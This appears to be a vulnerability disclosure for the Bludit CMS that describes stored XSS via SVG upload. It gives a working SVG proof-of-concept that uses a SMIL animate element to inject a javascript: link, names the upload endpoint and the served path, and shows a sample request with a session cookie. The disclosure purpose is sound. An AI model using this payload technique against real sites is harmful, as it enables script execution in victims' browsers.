# Stored XSS via SVG upload: sanitizer misses SMIL animate and XML processing instructions


## Summary


## Disclosure & Acknowledgment

A security advisory reporting this vulnerability was sent to the Bludit developers on November 11, 2026, following the project's [Security Policy](https://github.com/bludit/bludit/security).

However, I have not received any response or acknowledgment of my vulnerability report.

Proof:

![Evidence](evidence/image14.png)

## Walkthrough

> Endpoint: POST /admin/ajax/upload-images.

> Preconditions: logged in. Execution is browser-dependent.



PoC Script:
```
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="320" height="120">
  <a xlink:href="https://example.com/">
    <rect x="10" y="15" width="280" height="75" rx="12" fill="#2563eb"/>
    <text x="150" y="62" text-anchor="middle" font-family="Arial" font-size="24" font-weight="bold" fill="white">CLICK HERE</text>
    <animate attributeName="xlink:href" to="javascript:alert('XSS')" begin="0s" dur="1s" fill="freeze"/>
  </a>
</svg>
```

![Image 1](evidence/image1.png)


Upload it inside content:

![Image 1](evidence/image2.png)


Click on save, to submit the changes.

![Image 1](evidence/image3.png)


Intercept the request, copy the uuid and go to : /bl-content/uploads/pages/<uuid>/test.svg


```
GET /bl-content/uploads/pages/5930e761dc017a688fc1d98dfeecfdca/test.svg HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Origin: http://127.0.0.1:8090
Connection: keep-alive
Referer: http://127.0.0.1:8090/admin/edit-content/test-0
Cookie: BLUDIT-KEY=5c5e1a23320170d959c6d3377a31632e
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
```

![Image 1](evidence/image4.png)


![Image 1](evidence/image5.png)
